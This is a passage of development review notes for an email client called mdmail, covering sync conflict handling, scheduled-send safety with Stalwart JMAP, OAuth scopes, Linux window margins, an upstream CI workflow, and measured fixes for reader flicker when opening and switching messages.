  its own settings.json, keys, checkpoint and device ID; an edit during a sync runs from the fake's
  `FileNode/set`): merge, the paused-and-upgraded carry, a stale older-build list after a removal,
  a key following its connection with keys locked, an edit during the sync, the ordered baseline.
- Re-review: the carry's last fallback (local and document lists both changed) now decides per
  connection held here from the document's records and this device's own `devices[id].last_sync`:
  one whose record is at or below it is compared with the local list (a local edit goes out), one
  changed since keeps the document's version. A device never sends a removal for a connection it
  did not have: the older build's applied record for the list is one hash (`{"": digest}`), not
  ids, so a connection missing here may be one added elsewhere during a pause; it is never taken
  as removed, and the document's version comes in. Cost: a removal made with Assistant sync
  paused before the upgrade, with the list also changed elsewhere, is undone once (the connection
  comes back with its key; remove it again). After the carry the per-connection baseline holds the
  applied ids, and only those can become tombstones, so this build never has the gap. With no
  records or no check-in the local list is still edited in full (no removals either).
- `keep_keys_of_unremoved`: this device's key tombstone for a connection the file no longer names
  gives way when the connection is live after the sync, so a
  removal-made key tombstone never deletes a live connection's key; a key cleared on a named
  connection still goes out. `keep_live_connection_keys` keeps the strict `>`: a key cleared and
  its connection edited in one save share a stamp, and `>=` would send the cleared key back.
- Clock skew (`real_sync_tests`, a test clock per installation): an older build an hour behind
  still lands per connection after a normal sync; a device an hour ahead wins only against edits
  made before the other device synced its record; equal readings order by installation ID. No
  code change was needed.
- Also (external review): a browser sign-in keeps the Stalwart scopes it asked for
  (`Tokens::scopes_requested`, saved as `scopesRequested`; absent in an older saved session,
  which keeps the `scopesOffered` rule), and "sign in again" shows only for a scope asked for
  and not granted (`oauth::lacks_requested_scope`).
- Also: `claude_process::spawn` retries while Linux answers ExecutableFileBusy (the flaky
  `settings_tests_the_fake_cli_and_reports_its_version`).
- Unlikely, not handled: a removal that loses while keys are locked on every device that has the
  key; a stale older-build list removes a connection it never saw (as before R11, key kept).

## appearance-cleanup

- A1: Mica and Acrylic are gone. The "backdrop" setting is a removed key (`REMOVED_KEYS`: an old value in a settings file, backup or sync payload loads and is ignored; sync no longer lists it). `Shell::apply_backdrop`, `backdrop_for` and its test, the `cx.frost` marks, the over-chrome fills (`kit::fill`, the settings nav row, the rail and sidebar ink), `platform::win::hold_window_mode` with its test and the frosted-hover test are removed. The toolkit's backdrop defaults to Off and mdmail never asks for another, so the chrome is opaque everywhere. Windows: the window's dark flag is put back at mdmail's theme (`Shell::restore_window_mode`) on a theme change and when the window gets focus, since winit resets it on a setting change.
- A2: Corner radius removed, not wired. `cornerRadius` reached `Metrics.radius` (mail rows, rail, reader buttons, composer) and the mail window's menus, but Calendar, Contacts, Files, Admin, the Settings form and every card use fixed `tokens::RADIUS*` constants (about 200 uses, held by the token lint). It is a removed key now.
- M2: failed pictures are handled by the shell, not by a script in the message frame (the frame's sandbox and CSP are unchanged). The shell's `fix(d,f)` adds a capturing `error` listener to the frame's document and scans finished pictures with `naturalWidth` 0 and a src (SVG and src-less ones are skipped); `imgsDone` marks such a picture before the page counts as done, so the reveal does not show the glyph box. A failed `cid:` picture (missing, over 5 MB, or its download failed) loses its src and gets `data-blocked`, the quiet box of a blocked picture (`BLOCKED_IMG_CSS`, now always in the page). A failed web picture gets `data-broken` (`BROKEN_IMG_CSS`: display none) and, with alt text, a span after it with that text in the page's colour. Tests: `blocked_image_tests`, `reader_page_tests`. Not run: WebView2 and WKWebView.

## send-safety — scheduled send review fixes (R2, R8, R7)

- R2: `reschedule_submission` reads the new submission's answer through `operation_request` and `resubmit_reply`: `Made`, `Refused` (a SetError in `notCreated`, a method error that `definite_write_refusal` names, or a request refused before or at the HTTP level) or `Lost` (no reply, or an ambiguous method error such as `serverFail`). A lost answer is checked with `live_submission_of` (EmailSubmission/query by `emailIds`, then get): a pending or final submission other than the canceled original means the reschedule is done; none means the fallback (old time, then Drafts) runs as before. When the check fails too, `RESCHEDULE_UNKNOWN` comes back and nothing more is done (no fallback, the canceled record is not destroyed). The same check guards the fallback's own re-create. In the reader, `SchedUi.unsure` keeps the row and the reader open, turns the banner's buttons off and asks for a refresh until the list shows another submission for the row. Unlikely, not handled: a create the server is still working on when the check runs.
- R8: `cancel_submission` returns `DRAFTS_RESTORE_FAILED` when the cancel went through but the move to Drafts did not; the canceled record stays. The Scheduled reader now says the send is cancelled, that the message is in Sent for now, and offers Retry (`StatusAction::RetryDraftRestore`), which calls `restore_canceled_submission`: it checks the record is canceled and only moves the message (no second cancel). The Undo-send path keeps its own Retry and wording.
- R7: `scrollbars_blocked` / `block_scrollbars`: while a popup, a modal, a calendar dialog or the sign-in is up, the mail list's and the folder tree's bars let go (`Scroll::block`, which also cancels the repeat timer), from the event path, their timers and `popup_opened`, as `page_scroll` does for the page bars.
- Review fixes: every reschedule create carries `ifInState` = the cancel reply's `newState`; a `stateMismatch` (`Resubmit::Mismatch`) is checked with `live_submission_of` before any fallback, and a submission found there (`Resubmit::Found`, with its `sendAt`) counts as the reschedule when its time is nearer the new one (`nearer_new_time`). Stalwart (source at e8443460) never checks `ifInState` on EmailSubmission/set, so a lost answer whose first check finds nothing is checked again after `RECHECK_WAIT` (5 s) by `settle_lost_submission`. `live_submission_of` errs when the get returns fewer records than the query listed. The fake answers an `Err("HTTP 503 {problem}")` as that HTTP answer (`busy_problem`). The draft-move Retry keeps going on anything but a settling answer (`restore_retry_settled`). After `RESCHEDULE_UNKNOWN`, `sched_list_read` (run from `list_landed` / `list_changed`) settles the row: another submission means done; a gone row is checked with `rescheduled_submission`, and none there offers `StatusAction::MoveToDrafts`. A failed move after a cancel closes the reader (`sched_gone`). R7's event path needs a window `Cx`, which unit tests cannot build: its test covers the cx-free `scrollbars_blocked`.

## oauth-scopes

- S1: `pick_scope` adds `urn:stalwart:oauth:scope:security` and `...:settings` when `scopes_supported` lists them, never `...:full`. Stalwart source (`crates/common/src/auth/oauth/scope.rs`): `security` grants the SysAppPassword/ApiKey/Passkey/OAuthGrant/AccountPassword permissions, `settings` grants SysAccountSettings, SysPublicKey (and masked email on enterprise); a token without the scope lacks those permissions (JMAP `forbidden`; IMAP/SASL `insufficient_scope`). `security::result_of` turns a `forbidden` method error into "sign in again to allow this". Older tokens keep their scopes until the user signs in again. Not verified against a live server.
- S1 review fixes: `client_id` registers a new dynamic client on every sign-in and keeps nothing (`oauth-clients.json` is ignored: Stalwart signs the id with its OAuth key, so a kept one can stop decoding and the browser stops at `invalid_client`). On `invalid_scope` the sign-in retries once without the Stalwart scopes (for a configured client id, or a server that refuses them) and the sign-in page says so. `Tokens.scope` keeps the granted scope and `Tokens.scopes_offered` whether the server offered the scopes at sign-in (saved as `scope` / `scopesOffered`; absent in older entries). `security::explain` adds "sign in again" to the `forbidden` message only (`jmap::NO_PERMISSION`; `accountReadOnly` now says "This account is read-only.") for a session lacking security or settings that asked for them, or recorded no scope.

## send-guard

- The normal send's EmailSubmission/set keeps `ifInState` (servers that check it refuse a delayed submit), but Stalwart never checks it on EmailSubmission/set (source at e8443460, `crates/jmap/src/submission/set.rs`; Mailbox, Email and Vacation set do), and the comment now says so. An approved re-send of an unconfirmed send (`send_message_reviewed` with `approved`) first runs `settle_unconfirmed_submission` on the journaled send copy and the other copy with the same Message-ID: `live_submission_of` once, then again after `RESEND_RECHECK_WAIT` (5 s), or longer while the submit could still be in flight (`recheck_delay`: until `SUBMIT_IN_FLIGHT`, the 30 s request timeout, has passed since `missing_since`, the dispatch time). A held or sent submission found there finishes the send like a reconciled one (`finish_confirmed_send`); a failed look returns `SEND_RECHECK_FAILED`, sends nothing and keeps the journal unconfirmed; none on both looks lets the re-send go ahead.
- Other EmailSubmission/set creates: the reschedule creates (`reschedule_submission`) carry `ifInState` and were already guarded by send-safety (`settle_lost_submission`, `RESCHEDULE_UNKNOWN`). The read receipt create (`mdn.rs`) carries no `ifInState`. No automatic recovery creates a submission: `recovered_send` and `resolve_submission` only reconcile and fence the send copy.
- Not guarded, unlikely: an unscoped send (the unsubscribe mail; `Client::send` has no callers) drops its journal on `SEND_UNCONFIRMED`, so the user's next Send of it is a new message with no re-check.
- Known gap: the assistant's `send_message` tool (`assistant/tools/writing.rs`, the Email/set + EmailSubmission/set request and its "Sending was not confirmed" answer) does not use the send journal, so after a lost reply a re-confirmed tool call sends a new copy with no look for the first.
- Review fixes: the re-check reads every message with the Message-ID plus the send copy (`operation_copies`) instead of `operation_email`, which refuses two copies: a message to yourself has Sent and Inbox copies, and one that is no longer a draft counts as sent (`LateSend::Delivered`; no undo id). The dispatch time (`missing_since`) is stamped again before the identity MAIL FROM fallback's POST and after a lost answer (which covers the re-POST after a 401 renewal inside `post_transport`). The waits (`RESEND_RECHECK_WAIT`, `SUBMIT_IN_FLIGHT`) are real in tests too; `recheck_pause` records them there instead of sleeping. `SEND_RECHECK_FAILED` passes through `resend_error` and `send_error_note` as is. `reader_live_tests` now expects Stalwart to let a stale-`ifInState` submission cancel through (`updated` holds it), so it fails the day Stalwart starts checking; not run here (no live server).

## linux-pin-shadow

- Toolkit pinned at da081a3 (markdown-shared-rs #335, X11 margin with native children) with `host-shadow` and `client-margin`, and the `[patch.crates-io]` winit (89ace86) and softbuffer (dd18fec) forks from PR #19; both forks are one Wayland-only commit on the released 0.30.13 and 0.4.8. On Linux the main window already opens through `host::run_gtk` when X11 is reachable (`linux_host.rs`), so under XWayland it takes the `client-x11` route, on native Wayland `client`. `MD_SHADOW=none` or `MDSHARED_NO_SHADOW=1` turns it off.
- Margin: `Cx::window` (winit) is the surface, the client area plus the margin m on every side. `layout::Surface` learns the difference between `inner_size` and `Cx::size` at the start and on every `Resize`/`Scale` (the margin changes only with those: Wayland maximize or tile) and every former `layout::client_size` read subtracts it; before, the frame was laid out 2m too large (caption buttons, the sidebar's foot and menus cut off). The automation `resize W H` asks winit for W H plus the margin. The assistant's card-on-screen check (`window_card_on_screen`) uses the client rectangle inside the surface. Window place: `window_state::capture` saves the surface rectangle and `place::set` restores it as the surface, so the size does not grow; seen in a nested KWin over three starts after a move and resize (also with the margin off; a one-time 20 px move up there happens either way). Popups, menus, the native context menu, children, hit tests, the resize band and drag are the host's, in client coordinates.
- L1 had three causes, all seen in a nested `kwin_wayland --virtual --xwayland` on its own bus: (1) WebKitGTK's GPU path could not create its GBM buffers ("Failed to create GBM buffer") and the page stayed black: the reader's, cards' and file previews' views now run with `HardwareAccelerationPolicy::Never`; `MDMAIL_WEBKIT_GPU=1` (read once, `webview::linux::gpu_wanted`) leaves WebKitGTK's own policy as before. (2) winit installs its Xlib error handler over GDK's, keeps any error from GTK's own connection and panics at its next check ("Failed to unfocus input context: GLXBadWindow" on the first click into the page): `linux_host::keep_gtk_errors_from_winit` registers a winit error hook that takes the errors of GTK's display as handled; the first one is still written to stderr with its error and request codes. (3) The body menu's script posted `ctx:` without the shell's IPC token, so the Linux IPC check dropped every right-click: `mailview::stamp_post` stamps both scripts. Shots: `review/img/linux-pin-shadow/`.
- Not run: real KDE, GNOME, sway, a scale other than 1 with the margin; Windows and macOS (no change of behaviour there beyond the toolkit's own commits since 2e5eec9).


## toolkit-pin (8cd9875)

- Toolkit pinned at 8cd9875 (markdown-shared-rs #337, three X11 margin fixes from mdmail's first run); features and the `[patch.crates-io]` winit/softbuffer forks unchanged (the toolkit's manifests are identical between aca4682 and 8cd9875); Cargo.lock changes only the three git sources.
- Removed `linux_host::keep_gtk_errors_from_winit`: `host::run_gtk` registers the same winit Xlib error hook (GDK's display only) once per process. The first GTK X error is no longer written to stderr (the toolkit's hook is silent).
- `layout::Surface` is gone; the margin is no longer inferred from `inner_size` and `Cx::size`. `layout::client_size(cx)` and `layout::surface_size(cx, ..)` read `Cx::margin()` at each call (`(margin * scale).round()` device px) and subtract or add twice that: nothing is cached, since the host can change the margin with no `Resize` given to the app (a Resized while minimized or covered, toolkit host/run.rs). The assistant's card-on-screen check uses `Cx::content_rect()` (`None` on Wayland, as `inner_position` was). On X11 the margin stays non-zero while maximized; it is only used to convert.
- First size: the toolkit now grows the first X11 window by the margin, so the content opens at `ui::SIZE` (1280 x 800; before 1208 x 728). mdmail had no workaround of its own for this. Saved size: `window_state::capture` saves the surface and `place::set` restores it as the surface, which the toolkit does not grow; seen in a nested KWin (1000 x 640 content kept over three starts, margin on and off).
- L1 rechecked (Xvfb, real XTEST clicks): the page shows, a left click into it does not end the app, right-click opens the message menu at the pointer. L2 not reproduced in a nested KWin/XWayland: hide to the tray and show again draws the same translucent shadow as before (pixels identical), windowed and maximized, Auto and `MD_SHADOW=client`; `MD_SHADOW=none` has no margin. mdmail's tray path only calls `Cx::hide_window`/`show_window`, so a cause on a real desktop would be in the toolkit's show path.

## upstream-ci

- `spec/upstream.toml` records the checked Stalwart (v1.2.4) and Bulwark (1.22.2) versions; `.github/workflows/upstream.yml` (daily and by hand, off the push/PR path, `permissions: {}` with read-only jobs except watch/report, which write issues) opens an `upstream` issue per newer release with its notes and CHANGELOG sections fenced as text, runs the live tests against the official Stalwart image for the recorded and the latest version, runs Bulwark's own Sieve generator against mdmail's parser and generator, and on the daily run opens or comments on a failure issue. Docs: `docs/UPSTREAM.md`.
- Fixture `tools/stalwart-fixture.sh`: a `config.json` naming RocksDB skips Stalwart 1.x bootstrap mode, `STALWART_RECOVERY_ADMIN` is the admin, `x:Domain/set` + `x:Account/set` (creation reference) make barbican.test with alice/bob and random passwords, plus an Archive folder each (1.2 accounts have none) and `x:Http` `rateLimitAuthenticated` raised from 1000/min (the suite exceeds it back to back; restart applies it). `tools/stalwart-live-run.sh` runs `tools/stalwart-live-tests.txt` one process per test.
- Local run against v1.2.4 (30 tests): 28 pass. `live_mailsafe_undo_scopes_draft_save_edit_and_discard_to_the_submission_account` fails at reader_live_tests.rs:952: Stalwart 1.2.4 now checks `ifInState` on EmailSubmission/set (`crates/jmap/src/submission/set.rs` `assert_state`), so the stale cancel gets `stateMismatch`; the test asserted the old behaviour, and the send-guard notes above rest on it. `live_device_sync_guard_and_push` fails about half the time (5 of 10) at device_sync/remote.rs:275: the losing writer gets `Err("Someone else changed this…")` because `Client::call` turns the method-level `stateMismatch` into an error before `write_named`'s `Ok(false)` branch can see it.
- Bulwark round trip (`sieve::tests::bulwark_generated_scripts_round_trip`, ignored, `MDMAIL_TEST_BULWARK_DIR`): 6 cases identical; two marked known failures: Delivered to becomes `header "X-Unknown"` and version 1, and Bulwark 1.22's "Server rules (managed outside Bulwark)" region is dropped on save. A known failure that starts passing fails the job so the mark is removed. `settings-review` is also the live settings test's `MDMAIL_TEST_BULWARK_SCRIPT`.
- Not run here: the workflow itself on GitHub (gh api, issue creation, artifacts, the runner's Docker); the seven live tests that still use fixed passwords are not in the list.
- Review fixes: Bulwark's generator runs in its own job (`bulwark-generate`: no token, contents: read) and hands on only name-checked `*.sieve` and `cases.json` files (artifact `bulwark-scripts`); no other job runs Node. Every checkout has `persist-credentials: false`, and only `plan` looks releases up (outputs `recorded_bulwark`, `latest_bulwark`). `report` trusts nothing in the artifacts: only `live-<version>` and `bulwark` folders, titles built from them, one known status word, capped and fenced summaries. One issue covers a failed build or setup ("build or setup failed") for all legs, and the plan and generator jobs each have their own. A comment is added only when the failures' hash (hidden marker) changes, and an issue is commented on and closed once its check passes again. watch finds releases by a hidden marker `<!-- upstream:<key>:<tag> -->` in issues of any state, so closing an issue means "seen". The round trip must report "1 passed".

## reader-open-flash (fix/reader-open-flash)

Owner report (all platforms): clicking through the list, the reader showed its skeleton for 160-400 ms on almost every open, then faded the new message in over the previous one (a frame with both).
- Causes: (1) the shell's reveal faded the new frame in over the old one (`going`), and the page was shown again for the new message with the old frame still on it while the new one laid out (the host hid it only while the body loaded); (2) `motion_begin` gave a reader that showed a message its skeleton at once (no `SHOW_AFTER` wait); (3) no body was ever prefetched: `msgload::prefetch`/`prefetch_top` lost their callers when Slint went (1f39bccf), so every open of a message not opened in this run was a round trip (the body, then its conversation, in a row). Bodies are cached in memory only; nothing is kept on disk.
- Shell (`mailview.rs`): `away(bg)` takes the frame on screen (and any still under a fade) from view, at `show` and from the click (`Shell::page_away`); `over()` puts it back for the same message shown again (`webview::Under`: `Ground` another message, `Same` images or the conversation's fill, `Keep` new colours at its scroll). Another message is revealed without a fade, in one frame; `revealed` is posted a frame after the reveal (double rAF), so a page brought back on it shows its new picture.
- Host: `Rx::page_on`/`page_next` (the row the page shows / waits for) decide `Under`. Layers (Windows): while the page lays out another message, or its body loads after one was shown, it is held (`MailWeb::hold`: layer not drawn, WebView2 visible at its bounds, so it lays out at full speed; parked off the window it took about 100 ms longer), and the reader's ground, then its skeleton, shows; at most `PAGE_HOLD_MAX` (2.5 s). Windowed pages (fallback, macOS, Linux) are not held (a parked or hidden page lays out slower, WebKitGTK without parking not at all): they show their own blank ground once the body is there.
- Skeleton: `reader_gate` starts the wait at the open of each message; the skeleton shows only after `SHOW_AFTER` (150 ms), the plain ground before.
- Prefetch: `prefetch_bodies` at the click (list neighbours, `msgload::prefetch_ids`: two ahead, three while moving one row at a time, one behind) and at landing (plus the conversation's neighbours); the row under the pointer for 250 ms (`Timer::Prefetch`, `msgload::prefetch_one`). An uncached body asks for its conversation at the same time (`fetch`, one round trip), unless the list's copy names a conversation already cached. An open waits only for a prefetch of its message already under way; one still queued it takes off the queue and fetches itself (`fetch_for_open_in`). A message a prefetch refused (large inline images, winmail.dat) is not prefetched again until sign-out (`REFUSED`, by the body cache's generation). The demo with `MDMAIL_DEMO_LATENCY_MS` "fetches" the same rows after the delay (`demo_warm`).
- Measured (`tools/flicker/reader_open.py`, release, demo with `MDMAIL_DEMO_LATENCY_MS`, composed frames by Windows Graphics Capture, time from the click to the new message half in): latency 200 ms, before: next row 251 ms (skeleton at once, ~200 ms, in 5 of 7, the old message under the new one in 6 of 7), reopened 47 ms (old under new in 7 of 7); after: next row 28 ms (prefetched), reopened 29 ms, quick click-through 34 ms (28 opens), a jump to a row not prefetched 226 ms (ground, skeleton from 150 ms for ~60 ms), no frame with the old message after the click in any. Latency 400: before 446 ms next row; after 64 ms. Windowed fallback (`layers give-up`): 42/33/38 ms, cold 229 ms, none mixed. Dark, latency 100: a cold open 140 ms with no skeleton (before: 162 ms, skeleton 105 ms, old under new). Strips in `review/img/reader-open-flash/`.
- Not measured: macOS and Linux (CI builds and tests only); a live server (the demo's delay stands for it); messages with slow remote images (the page still waits up to 350 ms for them before it shows, `imgsDone`).

## c18-switch-speed

Owner report (Servo recording, three messages opened before, switched in turn): the image-heavy mail showed its header at once over an empty body for 130-150 ms on every return; the system WebView was faster but not instant.
- Causes (measured with `tools/flicker/switch_speed.py`: Windows Graphics Capture of every composed frame, three realistic mails with inline pictures, plus the app's `switch` stage events, `MDMAIL_SWITCH_TRACE=1` prints them): the click took the page from view at once (`away`) and put the list's header up, then the page was made again from scratch (a 1.4 MB mail: 7 ms to build, 7 ms to send, parse, layout, picture decoding; WebView2 `ready` about 90 ms after the click). A cached live body also waited one worker hop.
- Design: a cached message lands in the same call (`msgload::cached_for_open`, `open_message_now`). With a message's page on screen the open waits (`defer_open`): its page is made out of view (`__bb.prep`; staged outside the keep bounds, any size) while the message before stays, header and page. Once laid out the page goes on screen first (`__bb.front`), and when a frame with it has been drawn (`fronted`) the reader opens it, its header in the next frame; Servo's frames are held back until that frame (`MailWeb::freeze`, Windows). Keys acting on the message, automation commands and `PAGE_HOLD_MAX` open it at once; list navigation keys, another open, a selection elsewhere (A -> B -> A), leaving Mail, the full reader, the source view, an account change or sign-out give it up; a theme change opens it with its page made afresh. The view keeps up to four laid-out pages (`ui/webview/warm.rs`: pages left, neighbours made ahead only when they load nothing from the web), 6 MB of HTML each, 16 MB together.
- Correctness: Servo's gate is read from the engine (`MailWeb::remote_gate`, `may_stage`), never assumed after a shell reload; the remote-content verdict of a page made ahead is its own row's and login's (`allow_remote_for`), and `show_page` uses the made page only while allow and links-off still match; kept pages follow the body cache (removals checked when the page leaves, generation), the view's generation, a blank view, the reader closing and theme changes; measurements are kept per layout (view width, scale); leaving a conversation resets the page's scroll.
- Measured (release, demo, layers, 15 switches between the three mails, `switch_speed.py` with references from each message's first settled frame; two runs after review round 3): WebView2 whole message median 64 -> 56-60 ms, worst 136 -> 66-92 ms, blank body 15 -> 0 switches, mixed frames 48 -> 32-35: one frame of the old header over the new page in most switches, 1-3 partial frames when the page changes width, and in one run 2 single frames of a new header over the old page (WebView2 composes its page on its own; `fronted` is its word that the page was drawn). Servo median 60 -> 67-78 ms, worst 146 -> 103-109 ms, blank 15 -> 0, mixed frames 69 -> 40-41, none a new header over the old page (partial frames while the page fits a new width after the header changes).
- Review round 3: an open no longer wanted never opens, its page on screen or not (`pending_wanted` checked before the page goes on screen and at the open; the page swapped back, `__bb.unfront`); every way out of a page put on screen lets Servo's frames out (`end_front`, `Timer::FrontWatch`, a new view or document holds nothing back); Servo waits for a frame drawn after the page's acknowledgement (`mark_frames`); the open uses the message as cached now, and the page made for it only while body, remote and links verdicts still match (`pending_fresh`); typed text, Escape and Back never open a waiting message half made; Junk is read in the row's own account (`mail::in_junk_row`).
- Review round 4: only Windows Servo waits for a frame after `fronted` (`MailWeb::holds_frames`; Linux and macOS Servo open on the acknowledgement); only mail action keys open a waiting message first (`key_acts_on_message`: `n`, Back chords, Escape and moving keys never); j / k count from the waiting message; a page put on screen but never confirmed (the watch) opens without counting as shown, and its mark as read waits for the page's reveal; a Servo page given up is forgotten (`warm::Pages::forget`) and its held frame dropped; `fronted` waits three animation frames (with two, WebView2 drew 2 frames of a new header over the old page in round 3); `switch_speed.py` counts both mismatch directions. Measured on an idle machine: WebView2 median 57-59 ms, worst 94-111 ms, blank 0, new header over the old page 0 frames (two runs), old header over the new page 5-7 frames; Servo median 73-82 ms, worst 125-128 ms, blank 0, new header over the old page 0 (two runs), old header over the new page 0-2 frames, partial frames on width changes in 11-14 switches. With two CI jobs running on the machine the WebView2 renderer stalled 600-700 ms and the watch fired (GAPS).
- Review round 5: an open made by a timeout (the watch, or the 2.5 s wait limit) holds its mark as read and its read receipt until its own page (by show number) is revealed with the message still open (`HeldOpen`); a read or unread action, Back, closing the reader, another open or an account change drops them. The second key of a `g` sequence is resolved with the sequence armed, so `g s` / `g a` never open a waiting message; Shift+F10 in a text field never does either. `switch_speed.py` leaves unclassified headers out of the mismatch counts.
- Left: see GAPS 0.18 "Switching messages: header and page do not always change in one frame".
